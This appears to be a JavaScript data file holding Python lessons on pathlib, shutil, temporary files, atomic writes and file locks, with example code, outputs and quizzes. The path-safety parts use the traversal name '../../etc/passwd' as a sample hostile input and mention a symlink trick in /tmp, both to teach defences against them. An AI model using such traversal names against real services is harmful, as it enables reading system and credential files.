          "The right way: join, then resolve, then check. `target = (root / name).resolve()`, and then `target.is_relative_to(root.resolve())`. `resolve` clears away the `..` and follows links, so that no link leads outside either. Do not compare as text: `str(target).startswith(\"/data\")` also accepts `/data-secret`. Better still is not to use foreign names for files at all: store them under your own number, and put the original name into the database."],
      c: ["key","Join, resolve, then is_relative_to. Never compare paths as text."], bad: ["pure"], o: {"mem":{"l":"Foreign names","c":["name = \"../../etc/passwd\"","(root / name).resolve()","not below root: refused"],"hl":[2]}},
      f: [["pure","mem","bad","(root / name).resolve()"]], note: "target = (root / name).resolve(); target.is_relative_to(root.resolve())", m: ["name = \"../../etc/passwd\"","(root / name).resolve()","not below root: refused"] },
    { tag: "CONCEPT", n: "Windows and Linux", h: "What is different there?", 
      p: ["Upper and lower case: on Linux `A.txt` and `a.txt` are two files, on Windows and usually on macOS one. A backup from Linux can therefore lose a file on Windows. Names: Windows forbids `< > : \" | ? *`, a dot or blank at the end, and old device names such as `NUL` or `CON`. On Linux only `/` and the zero byte are forbidden. And an open file cannot be deleted or renamed on Windows; on Linux it disappears from the folder and lives on until the last one closes it.",
          "In code write paths always with `/`, `Path` understands it on Windows as well. In data that travels, such as a list of the saved files, store `p.as_posix()`, otherwise `a\\b` from Windows is a single file name on Linux. Get special places by function: `Path.home()`, `Path(__file__).parent` for files beside your code, never the current folder, since that depends on where somebody starts the program. For umlauts: macOS and Linux may write the same `ü` with different characters."],
      c: ["key","Write with /, store as_posix(), and start from __file__ or home, never from the current folder."], on: ["path"], o: {"mem":{"l":"Windows and Linux","c":["list.txt written on Windows with a\\b","read on Linux","one file called “a\\b”"],"hl":[2]}},
      f: [["path","mem","good","read on Linux"]], note: "ROOT = Path(__file__).resolve().parent", m: ["list.txt written on Windows with a\\b","read on Linux","one file called “a\\b”"] },
    { tag: "TRADE-OFF", n: "pathlib or os", h: "When is os.path better?", 
      p: ["`pathlib` is easier to read and makes fewer errors possible. It costs time: creating an object takes about a microsecond, and with a million files that is a second. Usually the disk takes much longer anyway. If a profile shows that paths are the bottleneck, work with `os.scandir` and texts at this one point. `os.path.join`, `basename` and `splitext` are not outdated, they do the same with texts, and in old code there is no hurry to replace them.",
          "More important is what stands at the edge of your functions. Take `str | os.PathLike` and make a `Path` of it immediately: `path = Path(path)`. Then callers can pass whatever they like. Return `Path`. In JSON, databases and logs write text, with `as_posix()`. And in tests take the `tmp_path` of pytest, a fresh folder for each test, instead of replacing the file system with mocks. A real folder finds the errors that your mock does not know."],
      c: ["key","Inside Path, at the edges text. Optimise only what a profile shows."], on: ["tree"], o: {"mem":{"l":"pathlib or os","c":["def save(path): path = Path(path)","caller passes str or Path","inside always a Path"],"hl":[2]}},
      f: [["tree","mem","good","caller passes str or Path"]], note: "with os.scandir(folder) as it: big = [e.name for e in it if e.stat().st_size > 10**6]", m: ["def save(path): path = Path(path)","caller passes str or Path","inside always a Path"] },
    { tag: "CASE", n: "The mirror", h: "Copy only what is new", 
      p: ["`keep` puts it together. Go through the source with `walk` and leave out `SKIP`. For each file calculate the path relative to the source, `p.relative_to(source)`, and put it behind the target. Compare size and time. If something is missing or different: create the folder with `mkdir(parents=True, exist_ok=True)`, then `copy2`. At the end look for files in the target that no longer exist in the source, and report them. Not delete: whoever deletes by accident wants their backup.",
          "Then the decisions which only become visible with real data. Links: follow or copy as a link? We copy them as links, otherwise a circle can run forever. Files that change while copying: compare the `stat` before and after, repeat if they differ. No permission: note it and go on, do not stop at file 3 of 90,000. And first show what would happen, `--dry-run`. That is why planning and doing are two functions: `plan()` returns a list, `apply()` works through it."],
      c: ["key","Separate planning from doing. Then a dry run costs nothing and tests are easy."], on: ["target"], o: {"mem":{"l":"The mirror","c":["90,000 files, 12 changed","compare size and time","12 copies"],"hl":[2]}},
      f: [["target","mem","good","compare size and time"]], note: "rel = p.relative_to(source); dst = target / rel", m: ["90,000 files, 12 changed","compare size and time","12 copies"] },
    { tag: "INTERVIEW", n: "Safe with paths", h: "“How do you store files that users upload?”", 
      p: ["First the name: never use it as a path. My own number as the name, the original only as text in the database. If a name has to be used, then join, `resolve`, `is_relative_to`. Then where: a folder outside the web root, many subfolders if there are millions, since huge folders are slow to list. How: write into a temporary file, limit the size, rename at the end. And the content: do not trust the ending, look at the first bytes.",
          "Follow-ups: “How do you find all large files?” `walk` with one `stat` each, as a generator. “rename or move?” `rename` is a new name on the same drive, `move` copies if necessary. “Why does your test fail only on Windows?” Case, open files, line endings, separators in stored paths. “exists() and then open(), what is wrong with it?” The gap between them: just open and catch `FileNotFoundError`. And if they ask about pathlib: attributes calculate, methods ask the disk."],
      c: ["key","Foreign names are data, not paths."], on: ["target"], o: {"mem":{"l":"Safe with paths","c":["“How do you store uploads?”","own name, outside, temporary, checked","no path from outside"],"hl":[2]}},
      f: [["target","mem","good","own name, outside, temporary, checked"]], note: "store / id[:2] / id   ← original name only in the database", m: ["“How do you store uploads?”","own name, outside, temporary, checked","no path from outside"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["Paths are objects with a structure, not texts: join them with `/`, take them apart by attributes, change them with `with_…`. `rglob` for a pattern, `walk` when branches are to be left out. One `stat` instead of three questions, and never trust that the answer still holds. For a backup `copy2`, for overwriting `replace`, before `rmtree` a check.",
          "Paths from outside are resolved and compared as paths. What travels is stored with `as_posix()`. And plan before you do something, so that a dry run is possible. `keep` now finds and copies its files. But what does the target look like if the power fails in the middle of a copy? Half a file, with the right name. The next lesson deals with that."],
      c: ["key","Calculate with paths, ask the disk rarely, check before deleting, and plan before doing."], on: ["tree"], o: {"mem":{"l":"The rules","c":["source, target","walk, stat, copy2","only what is new"],"hl":[2]}},
      f: [["tree","mem","good","walk, stat, copy2"]], note: "plan(source, target) → list   ·   apply(list)", m: ["source, target","walk, stat, copy2","only what is new"],
      table: [["Task","Tool"],["join, take apart","`/`, `.name`, `.stem`, `.suffix`, `.parent`"],["search with a pattern","`rglob(\"*.jpg\")`, `sorted` if the order counts"],["leave out branches","`walk()` and `dirs[:] = …`"],["copy with times","`shutil.copy2`, `copytree`"],["overwrite on every system","`p.replace(target)`"],["name from outside","`(root / name).resolve()`, `is_relative_to`"]] },
  ],
  code: { title: 'PYTHON', name: "paths.py", src: `# Paths calculate: the same results on every system
from pathlib import PurePosixPath as P, PureWindowsPath as W

p = P("photos") / "2026" / "sea.tar.gz"
print(p, "|", p.name, "|", p.stem, "|", p.suffix, p.suffixes, "|", p.parent, "|", p.parts)
print(p.with_suffix(".zip"), p.with_name("mountain.jpg"), p.with_stem("lake"))
print("absolute wins:", P("/data") / "/etc", "| .. stays:", P("a/../b"))

w = W(r"C:\\Users\\ann\\list.txt")
print("Windows path on any system:", w.name, w.drive, w.as_posix())
print("same path?", W("A/b.TXT") == W("a/B.txt"), P("A/b.TXT") == P("a/B.txt"))

print(P("/data/a/b.txt").relative_to("/data"), P("/data/a").relative_to("/data/c", walk_up=True))
print("as text:", str(P("/data-secret/x")).startswith("/data"), "| as path:", P("/data-secret/x").is_relative_to("/data"))
print("pattern:", P("src/a/b.py").full_match("src/**/*.py"), P("src/b.py").full_match("src/**/*.py"), P("src/a/b.py").full_match("src/*.py"))`, out: `photos/2026/sea.tar.gz | sea.tar.gz | sea.tar | .gz ['.tar', '.gz'] | photos/2026 | ('photos', '2026', 'sea.tar.gz')
photos/2026/sea.tar.zip photos/2026/mountain.jpg photos/2026/lake.gz
absolute wins: /etc | .. stays: a/../b
Windows path on any system: list.txt C: C:/Users/ann/list.txt
same path? True False
a/b.txt ../a
as text: True | as path: False
pattern: True True False
` },
  codes: [{ title: 'PYTHON', name: "mirror.py", src: `# The heart of keep: plan first, then do
import os
import shutil
import tempfile
from pathlib import Path

SKIP = {".git", "node_modules", "__pycache__"}

def files(root):
    for folder, dirs, names in root.walk():
        dirs[:] = sorted(d for d in dirs if d not in SKIP)      # do not even go in
        for name in sorted(names):
            yield (folder / name).relative_to(root)

def fingerprint(path):
    s = path.stat()                                            # one question, two answers
    return s.st_size, int(s.st_mtime)

def plan(source, target):
    wanted = list(files(source))
    for rel in wanted:
        if not (target / rel).exists():
            yield "new", rel
        elif fingerprint(source / rel) != fingerprint(target / rel):
            yield "changed", rel
    if target.exists():
        for rel in sorted(set(files(target)) - set(wanted)):
            yield "only in the backup", rel                    # report, do not delete

def apply(steps, source, target):
    for what, rel in steps:
        if what != "only in the backup":
            (target / rel).parent.mkdir(parents=True, exist_ok=True)
            shutil.copy2(source / rel, target / rel)           # copy2: the times come along
        print(f"  {what}: {rel.as_posix()}")

def inside(root, name):
    """A path from outside: join, resolve, check."""
    path = (root / name).resolve()
    if not path.is_relative_to(root.resolve()):
        raise PermissionError(name)
    return path

base = Path(tempfile.mkdtemp())
source, target = base / "source", base / "backup"
for name in ("a.txt", "photos/sea.jpg", "photos/old/lake.jpg", "node_modules/x/y.js"):
    p = source / name
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(name, encoding="utf-8")
    os.utime(p, (1_700_000_000, 1_700_000_000))

print("first run"); apply(list(plan(source, target)), source, target)
print("second run"); apply(list(plan(source, target)), source, target)
(source / "a.txt").write_text("changed text", encoding="utf-8")
(source / "photos/sea.jpg").unlink()
print("third run"); apply(list(plan(source, target)), source, target)

for name in ("photos/old/lake.jpg", "../source/a.txt", "photos/../../x", str(base / "source")):
    try:
        print("ok     ", inside(target, name).relative_to(target.resolve()).as_posix())
    except PermissionError:
        print("refused")
shutil.rmtree(base)
print("cleaned up:", not base.exists())`, out: `first run
  new: a.txt
  new: photos/sea.jpg
  new: photos/old/lake.jpg
second run
third run
  changed: a.txt
  only in the backup: photos/sea.jpg
ok      photos/old/lake.jpg
refused
refused
refused
cleaned up: True
` }],
  quiz: [["What is `Path(\"/data\") / \"/etc/passwd\"`?",["/data/etc/passwd","A ValueError","/etc/passwd"],2,"An absolute right side wins. With names from outside: resolve and is_relative_to."],["How do you leave out `node_modules` without visiting it?",["`walk()` and removing the name from `dirs`","`rglob` and an `if` in the loop","`glob(\"!node_modules\")`"],0,"walk goes only into what is still in the list."],["Which function also takes the times along?",["shutil.copy","shutil.copy2","shutil.copyfile"],1,"Without the times every copy looks changed at the next run."]],
  cheat: ["Join `a / b`; take apart `.name .stem .suffix .suffixes .parent .parts`; change `.with_name .with_stem .with_suffix`.","Attributes calculate, methods ask the disk; `Pure…Path` works for foreign systems; `resolve()` follows links and `..`.","Search: `iterdir()`, `glob(\"*.x\")`, `rglob`, `walk()` with `dirs[:] = …`; the order is not fixed, use `sorted`.","Copy: `copyfile` content, `copy` + rights, `copy2` + times, `copytree(…, dirs_exist_ok=True)`, since 3.14 `p.copy(…)`.","`rename`: Linux overwrites, Windows refuses; `replace` always overwrites; `shutil.move` also to other drives.","Before `rmtree`: `p != base and p.is_relative_to(base)`; single files `unlink(missing_ok=True)`.","From outside: `t = (root / name).resolve()`, then `t.is_relative_to(root.resolve())`, never `startswith`.","Travelling: `as_posix()`; beside the code: `Path(__file__).parent`; `mkdir(parents=True, exist_ok=True)`."],
}),
/* == end pathlib-shutil == */
/* == atomic-temp-files == */
'atomic-temp-files': lesson({
  min: 30,
  learn: ["Create temporary files safely and clean them up","Replace a file so that nobody ever sees half of it","Say what os.replace guarantees, and what not","Make the change survive a power failure","Prevent two processes from working at the same time","Recognise lost updates in files"],
  met: ["Input", "Operation", "Result"],
  boxes: [["prog","Program","code","writes the new version"],["temp","Temporary file","doc","same folder"],["real","Real file","db","always complete"],["other","Other process","user","reads or writes too"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "Half a file", h: "What is in the file after a crash?", 
      p: ["`keep` remembers its state in `state.json`: which files were saved, when, how big. It writes it like most programs do: `open(\"state.json\", \"w\")`, then `json.dump`. One night the computer is switched off exactly in between. The next morning `keep` does not start: `JSONDecodeError`. The file has 0 bytes. The old state is gone, the new one was never finished, and because of it the tool wants to save 90,000 files again.",
          "The cause is the order: `\"w\"` first empties the file and only then writes. In between lies a time in which neither the old nor the new version exists. With large files that is seconds. A crash, a full disk, an exception in `json.dump`, all of them hit exactly this gap. In this lesson we close it. It takes about ten lines, and databases, editors and package managers all do it in the same way: first write beside it, then swap."],
      c: ["key","open(…, \"w\") destroys the old version before the new one exists."], bad: ["real"], o: {"mem":{"l":"Half a file","c":["state.json with 90,000 entries","\"w\" empties it, power off","0 bytes"],"hl":[2]}},
      f: [["real","mem","bad","\"w\" empties it, power off"]], note: "with open(\"state.json\", \"w\") as f: json.dump(state, f)   ← the gap", m: ["state.json with 90,000 entries","\"w\" empties it, power off","0 bytes"] },
    { tag: "CONCEPT", n: "tempfile", h: "Where do I put something for a short time?", 
      p: ["The module `tempfile` creates files and folders with names that nobody can guess and that surely did not exist before. `TemporaryDirectory()` as a `with` block is the most practical: a folder of your own, at the end everything in it is gone. `NamedTemporaryFile()` is one file, `mkstemp()` and `mkdtemp()` are the simple versions without cleaning up. The place is chosen by the system, `tempfile.gettempdir()`, often `/tmp`, and there the environment variable `TMPDIR` can change it.",
          "Why not simply `/tmp/keep.txt`? Because everybody may write to `/tmp`. If two runs use the same name, they overwrite each other. And an attacker can put a link with this name there in advance that points to a file of yours; your program then overwrites it. `tempfile` uses a random name and creates the file with `O_EXCL`, so it must be new, and only you may read it. The old function `mktemp` returns only a name, that is the same gap again: do not use it."],
      c: ["key","TemporaryDirectory for almost everything. Never a fixed name in /tmp."], on: ["temp"], o: {"mem":{"l":"tempfile","c":["with TemporaryDirectory() as d:","work in the folder","at the end it is gone, also after an error"],"hl":[2]}},
      f: [["temp","mem","good","work in the folder"]], note: "with tempfile.TemporaryDirectory(prefix=\"keep-\") as d: …", m: ["with TemporaryDirectory() as d:","work in the folder","at the end it is gone, also after an error"] },
    { tag: "CONCEPT", n: "Named and closed", h: "Why can another program not open it on Windows?", v: "Python 3.12", 
      p: ["`NamedTemporaryFile` deletes itself when it is closed. On Linux another program can meanwhile open it by its name. On Windows it cannot, as long as you have it open, and if you close it, it is gone. For years people helped themselves with `delete=False` and forgot to clean up. Since 3.12 there is `delete_on_close=False`: you may close it, another program may read it, and it is deleted only at the end of the `with` block.",
          "If only your own process needs the data, you do not need a name. `TemporaryFile()` has none on Linux, so nobody else can find it. And `SpooledTemporaryFile(max_size=10_000_000)` keeps the content in memory and moves to the disk only when it becomes larger. Web frameworks receive uploads in this way: small pictures never touch the disk, big videos do not fill the memory. In doubt take the folder: in it you may create, close, and rename as many files as you like."],
      c: ["key","For another program: delete_on_close=False, or simply a file in a TemporaryDirectory."], on: ["temp"], o: {"mem":{"l":"Named and closed","c":["f.write(…); f.close()","delete_on_close=False","still there until the end of with"],"hl":[2]}},
      f: [["temp","mem","good","delete_on_close=False"]], note: "with NamedTemporaryFile(delete_on_close=False) as f: …", m: ["f.write(…); f.close()","delete_on_close=False","still there until the end of with"] },
    { tag: "SOLUTION", n: "Write and replace", h: "How does the file always stay complete?", 
      p: ["Three steps. One: write the new version into a temporary file in the same folder. Two: close it. Three: `os.replace(tmp, \"state.json\")`. The third step is atomic: the name points either to the old or to the new version, never to something in between. If the program crashes before it, the old file is untouched and a useless temporary file is left over. If it crashes afterwards, everything is done.",
          "Atomic means here: for everybody who looks. A reader who opens the file at any moment gets a complete version, old or new. If they opened the old one before, they read it to the end on Linux, since the content lives on until the last one closes it. Note the word `replace`: `os.rename` does the same on Linux, but on Windows it refuses if the target exists. `os.replace` overwrites on both. This trick is the most important one in this module."],
      c: ["key","Write beside it, close, os.replace. The name always points to a complete version."], on: ["real"], o: {"mem":{"l":"Write and replace","c":["state.json.tmp complete","os.replace(tmp, state.json)","old or new, never half"],"hl":[2]}},
      f: [["real","mem","good","os.replace(tmp, state.json)"]], note: "os.replace(tmp, path)", m: ["state.json.tmp complete","os.replace(tmp, state.json)","old or new, never half"] },
    { tag: "PROBLEM", n: "The same folder", h: "Why not write into /tmp?", 
      p: ["Renaming is only possible within a file system. `/tmp` is often one of its own, sometimes even in memory. `os.replace(\"/tmp/x\", \"/home/ann/state.json\")` then ends with `OSError: Invalid cross-device link`. And whoever turns to `shutil.move` in this case has lost the guarantee: it copies, and during copying the target is half full. So the temporary file belongs in the folder of the target: `dir=path.parent`. That also has the advantage that a full disk shows itself before the swap.",
          "Three more small things. `mkstemp` creates files that only you can read, `0o600`. If the web server is to read `state.json`, you have to set the old rights again, `shutil.copymode(path, tmp)`. If `path` is a link, `replace` replaces the link itself by a file; take `path.resolve()` first if you do not want that. And clean up: in the case of an exception delete the temporary file, otherwise after a year there are thousands of them."],
      c: ["warn","The temporary file belongs beside the target, not in /tmp. Otherwise the swap becomes a copy."], bad: ["temp"], o: {"mem":{"l":"The same folder","c":["tmp in /tmp, target in /home","os.replace","OSError: cross-device link"],"hl":[2]}},
      f: [["temp","mem","bad","os.replace"]], note: "tempfile.NamedTemporaryFile(dir=path.parent, delete=False)", m: ["tmp in /tmp, target in /home","os.replace","OSError: cross-device link"] },
    { tag: "THEORY", n: "Power failure", h: "Is replace enough if the power fails?", 
      p: ["Against a crash of the program, yes. Against a power failure not certainly. The system writes contents and names to the drive at different times. It may put the new name down first and the content only seconds later. If the power fails in between, `state.json` points to a new file with 0 bytes. That really happened to many people in 2009 when the file system ext4 was introduced. Today it catches the most frequent case, but you should not rely on it.",
          "The remedy: before `replace`, `f.flush()` and `os.fsync(f.fileno())`. Then the content surely arrives before the name. Whoever also wants to be certain that the new name itself survives calls `fsync` for the folder as well, on Linux: `fd = os.open(folder, os.O_RDONLY); os.fsync(fd)`. Without it you may see the old version after the power failure, complete, which is mostly fine. Decide by the value of the data: for a cache leave out `fsync`, for a state on which others rely do not."],
      c: ["key","fsync before replace: first the content, then the name."], on: ["real"], o: {"mem":{"l":"Power failure","c":["replace without fsync, power failure","the name was faster than the content","new file, 0 bytes"],"hl":[2]}},
      f: [["real","mem","good","the name was faster than the content"]], note: "f.flush(); os.fsync(f.fileno()); os.replace(tmp, path)", m: ["replace without fsync, power failure","the name was faster than the content","new file, 0 bytes"] },
    { tag: "CASE", n: "atomic_write", h: "What does it look like as a tool?", 
      p: ["As a context manager it can be used like `open`: `with atomic_write(\"state.json\") as f: json.dump(state, f)`. When entering, it creates the temporary file beside the target. In the block you write as usual. At the end without an error: `flush`, `fsync`, close, take over the rights, `replace`. With an error: close, delete the temporary file, pass on the exception. The old file was never touched, not even when `json.dump` finds an object in the middle that it cannot convert.",
          "That last case is more frequent than a power failure. `json.dump` writes piece by piece, and with a `datetime` it breaks off in the middle of the file. With `open(…, \"w\")` the state is destroyed by a simple programming error. With `atomic_write` you get the exception and still have the old file. On PyPI there are ready packages for this, and many big libraries have their own version. The fifteen lines in the program of this lesson are enough for most purposes."],
      c: ["key","Success: replace. Error: delete. The old version is safe in both cases."], on: ["prog"], o: {"mem":{"l":"atomic_write","c":["json.dump fails in the middle","tmp is deleted","state.json unchanged"],"hl":[2]}},
      f: [["prog","mem","good","tmp is deleted"]], note: "with atomic_write(path) as f: json.dump(state, f)", m: ["json.dump fails in the middle","tmp is deleted","state.json unchanged"] },
    { tag: "PROBLEM", n: "Lost updates", h: "Two programs, one file: what goes wrong?", 
      p: ["Atomic replacing prevents half files. It does not prevent somebody from being overwritten. `keep` runs by schedule, and at the same time you start it by hand. Both read `state.json` with 100 entries. The first one adds 5 and writes 105. The second one adds 3 to its old 100 and writes 103. Both writes were atomic, the file is always valid, and 5 entries are gone. Nobody notices, there is no error message.",
          "That is the well-known “lost update”, as in databases. Reading, changing and writing belong together, and during this time nobody else may do it. There are three ways out. A lock: whoever wants to change something gets it first. A check: note the state when reading, and before writing see whether it is still the same, otherwise begin again. Or no shared file at all: each process writes its own, and somebody puts them together. For more than one or two writers a real database is the simplest one: SQLite."],
      c: ["warn","Atomic is not the same as alone. Read, change, write needs a lock."], bad: ["other"], o: {"mem":{"l":"Lost updates","c":["both read 100, write 105 and 103","the second one overwrites the first","5 entries lost"],"hl":[2]}},
      f: [["other","mem","bad","the second one overwrites the first"]], note: "read → change → write   ← here nobody may come in between", m: ["both read 100, write 105 and 103","the second one overwrites the first","5 entries lost"] },
    { tag: "CONCEPT", n: "A lock file", h: "How does only one of them run?", 
      p: ["The simplest lock is a file: `open(\"keep.lock\", \"x\")`. Whoever can create it has the lock, the other gets a `FileExistsError`. That is atomic, since checking and creating are a single step in the system. At the end it is deleted. Write your process number into it, then it is possible to see who holds it. This works on every system and needs no library.",
          "The weak point: if the program crashes, the file is left lying there, and nobody ever gets the lock again. You know this from the messages “another process is running, delete the lock file if not”. You can check whether the process with this number is still alive, but numbers are given out again, and two who clean up at the same time delete each other’s fresh lock. So for a lock that has to be released reliably, use the operating system. That is the next step."],
      c: ["key","open(…, \"x\") is an atomic lock, but it stays behind after a crash."], on: ["other"], o: {"mem":{"l":"A lock file","c":["keep.lock exists","open(\"keep.lock\", \"x\")","FileExistsError: the other one is running"],"hl":[2]}},
      f: [["other","mem","good","open(\"keep.lock\", \"x\")"]], note: "with open(\"keep.lock\", \"x\") as f: f.write(str(os.getpid()))", m: ["keep.lock exists","open(\"keep.lock\", \"x\")","FileExistsError: the other one is running"] },
    { tag: "SOLUTION", n: "Locks of the system", h: "Who releases it after a crash?", 
      p: ["The operating system can put a lock on an open file: `fcntl.flock(f, fcntl.LOCK_EX | fcntl.LOCK_NB)` on Linux and macOS, `msvcrt.locking` on Windows. The decisive advantage: when the process ends, no matter how, the system releases it. No remains, no guessing. Without `LOCK_NB` it waits until the lock is free, with it there is a `BlockingIOError` at once. The package `filelock` hides the difference between the systems and can wait with a time limit.",
          "Three rules. Lock a file of its own, `state.json.lock`, never `state.json` itself: this is replaced, and then each one would hold a lock on another file. Never delete the lock file, it may lie there empty. And these locks are only an agreement: whoever does not ask for the lock can write all the same. On network drives they are not reliable. If several computers are involved, you need a database or a lock service."],
      c: ["key","A lock of the system ends with the process. Lock a separate file and leave it lying there."], on: ["other"], o: {"mem":{"l":"Locks of the system","c":["process holds flock, is killed","the system closes its files","the lock is free"],"hl":[2]}},
      f: [["other","mem","good","the system closes its files"]], note: "fcntl.flock(f, fcntl.LOCK_EX | fcntl.LOCK_NB)", m: ["process holds flock, is killed","the system closes its files","the lock is free"] },
    { tag: "TRADE-OFF", n: "File or database", h: "When is a file no longer enough?", 
      p: ["Replacing a whole file has a price: for one changed entry everything is written anew. With a state of 50 KB that is nothing, with 500 MB at each change it is much. Next stage: append only. A journal, one line per change, and at the start it is read from the beginning. Appending is cheap, and a crash damages at most the last line, which you recognise and leave out. From time to time you write the whole state anew, atomically, and begin an empty journal.",
          "Whoever has understood this has understood the basic idea of databases: write-ahead log and checkpoint. And that is the point at which you should ask why you are building one yourself. `sqlite3` is in the standard library, it can do transactions, locks between processes and crash safety, tested by billions of devices. My rule: configuration and small state as a file with `atomic_write`; several writers, many entries or queries: SQLite."],
      c: ["key","Small and one writer: atomic file. Many entries or several writers: SQLite."], on: ["real"], o: {"mem":{"l":"File or database","c":["one line changed, 500 MB written","journal or SQLite","only the change is written"],"hl":[2]}},
      f: [["real","mem","good","journal or SQLite"]], note: "INSERT INTO saved(path, size, mtime) VALUES (?, ?, ?)", m: ["one line changed, 500 MB written","journal or SQLite","only the change is written"],
      table: [["Need","Choice"],["configuration, small state","file with `atomic_write`"],["many small additions","journal, append only"],["several writers, queries","SQLite"],["several computers","database server"]] },
    { tag: "INTERVIEW", n: "Safe saving", h: "“How do you save a file safely?”", 
      p: ["Tell it as a series of questions. What if the program crashes while writing? Write beside it and `os.replace`. Why in the same folder? Because renaming works only within a file system. What if the power fails? `fsync` before it, and if the name counts as well, the folder too. What does a reader see at the same time? Always a complete version. What if two write? Then a lock, since atomic replacing does not prevent lost updates.",
          "Follow-ups: “Is appending atomic?” On a local disk a single small call practically yes, but there is no general promise, so give each line a check or recognise a broken last one. “How do you make sure that a cron job does not run twice?” A lock of the system with `LOCK_NB`, and end quietly if it is taken. “Why not a lock file with x?” It is left behind after a crash. “What about Windows?” `os.replace` works, but fails with a `PermissionError` while somebody has the target open: try again briefly."],
      c: ["key","Crash, power, readers, writers: four questions, four answers."], on: ["real"], o: {"mem":{"l":"Safe saving","c":["“save safely?”","tmp, fsync, replace, lock","complete at every moment"],"hl":[2]}},
      f: [["real","mem","good","tmp, fsync, replace, lock"]], note: "lock → read → change → tmp → fsync → replace → release", m: ["“save safely?”","tmp, fsync, replace, lock","complete at every moment"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["Never empty a file that somebody still needs, not even for a moment. Write the new version beside it, secure it, and swap it with `os.replace`. The temporary file lies in the same folder, is deleted after an error, and gets the old rights. For everything short-lived there is `TemporaryDirectory`, never a fixed name in `/tmp`.",
          "Atomic replacing protects against half files, not against overwriting each other. If several change something, reading, changing and writing need a lock, best one of the system, on a file of its own. And if it becomes complicated, take SQLite. `keep` now survives crashes and double starts. Next it is to call other programs, `git` and `ffmpeg`, and there too it can get stuck without an error message."],
      c: ["key","Beside it, fsync, replace. And a lock if there is more than one writer."], on: ["prog"], o: {"mem":{"l":"The rules","c":["crash, power failure, two processes","replace, fsync, lock","the state stays right"],"hl":[2]}},
      f: [["prog","mem","good","replace, fsync, lock"]], note: "with lock, atomic_write(path) as f: …", m: ["crash, power failure, two processes","replace, fsync, lock","the state stays right"],
      table: [["Danger","Remedy"],["crash while writing","temporary file and `os.replace`"],["`cross-device link`","temporary file in the folder of the target"],["power failure","`os.fsync` before `replace`"],["two writers","lock around read, change, write"],["lock left behind","lock of the system instead of a lock file"],["fixed name in `/tmp`","`tempfile`"]] },
  ],
  code: { title: 'PYTHON', name: "atomic.py", src: `# atomic_write: the file is complete at every moment
import json
import os
import shutil
import tempfile
from contextlib import contextmanager
from datetime import date
from pathlib import Path

@contextmanager
def atomic_write(path, *, durable=True):
    path = Path(path)
    f = tempfile.NamedTemporaryFile("w", dir=path.parent, prefix=f".{path.name}.", suffix=".tmp",
                                    encoding="utf-8", newline="\\n", delete=False)
    try:
        with f:
            yield f
            f.flush()
            if durable:
                os.fsync(f.fileno())            # first the content …
        if path.exists():
            shutil.copymode(path, f.name)       # keep the old rights
        os.replace(f.name, path)                # … then the name
    except BaseException:
        os.unlink(f.name)
        raise

folder = Path(tempfile.mkdtemp())
state = folder / "state.json"
state.write_text('{"saved": 100}', encoding="utf-8")
broken = {"saved": 101, "last": date(2026, 12, 26)}     # json cannot write a date

def careless(data):
    with open(state, "w", encoding="utf-8") as f:
        json.dump(data, f)

def careful(data):
    with atomic_write(state) as f:
        json.dump(data, f)

for save in (careful, careless):
    try:
        save(broken)
    except TypeError as e:
        print(f"{save.__name__}: {e}")
    print("   file:", state.read_text(encoding="utf-8"))
    print("   in the folder:", sorted(p.name for p in folder.iterdir()))

careful({"saved": 101})
print("repaired:", json.loads(state.read_text(encoding="utf-8")))`, out: `careful: Object of type date is not JSON serializable
   file: {"saved": 100}
   in the folder: ['state.json']
careless: Object of type date is not JSON serializable
   file: {"saved": 101, "last": 
   in the folder: ['state.json']
repaired: {'saved': 101}
` },
  codes: [{ title: 'PYTHON', name: "updates.py", src: `# Atomic is not alone: a lost update, a lock file, and a check before writing
import json
import os
import tempfile
from pathlib import Path

folder = Path(tempfile.mkdtemp())
state = folder / "state.json"

def save(data, path=state):
    tmp = path.with_name(path.name + f".{os.getpid()}.tmp")
    tmp.write_text(json.dumps(data), encoding="utf-8")
    os.replace(tmp, path)

def load():
    return json.loads(state.read_text(encoding="utf-8"))

save({"files": 100})
a, b = load(), load()                          # two processes read at the same time
a["files"] += 5; save(a)
b["files"] += 3; save(b)
print("lost update:", load(), "instead of 108")

class Taken(Exception):
    pass

class LockFile:
    """Only for showing the idea: it stays behind after a hard crash."""
    def __init__(self, path):
        self.path = Path(path)
    def __enter__(self):
        try:
            with open(self.path, "x") as f:    # check and create in one step
                f.write("process 4711")
        except FileExistsError:
            raise Taken(self.path.read_text()) from None
    def __exit__(self, *exc):
        self.path.unlink()

lock = LockFile(folder / "state.json.lock")
with lock:
    try:
        with lock:
            print("never")
    except Taken as e:
        print("second one: held by", e)
with lock:
    print("free again")

def update(change, before_writing=lambda: None):
    """Without a lock: version number, and once more if somebody was faster."""
    for attempt in range(1, 6):
        old = load()
        new = change(dict(old)) | {"version": old.get("version", 0) + 1}
        before_writing()
        if load().get("version", 0) == old.get("version", 0):     # a small gap remains here: a lock closes it
            save(new)
            return attempt
    raise RuntimeError("too much traffic")

save({"files": 100, "version": 1})
others = [lambda: save({"files": 105, "version": 2})]
tries = update(lambda d: d | {"files": d["files"] + 3}, lambda: others.pop()() if others else None)
print("with a version:", load(), "in", tries, "attempts")`, out: `lost update: {'files': 103} instead of 108
second one: held by process 4711
free again
with a version: {'files': 108, 'version': 3} in 2 attempts
` }],
  quiz: [["Why must the temporary file lie in the folder of the target?",["Because of the rights in /tmp","Because renaming is atomic only within one file system","So that it is found more quickly"],1,"Over the border it is an error, or a copy that can stop halfway."],["What does `os.replace` NOT prevent?",["That a reader sees half a file","That a crash destroys the old version","That a second process overwrites the changes of the first"],2,"Atomic is not alone. For read, change, write you need a lock."],["What is the advantage of a lock of the system over a lock file?",["It is released when the process ends, even after a crash","It works better over the network","It needs no file"],0,"A lock file created with x stays behind."]],
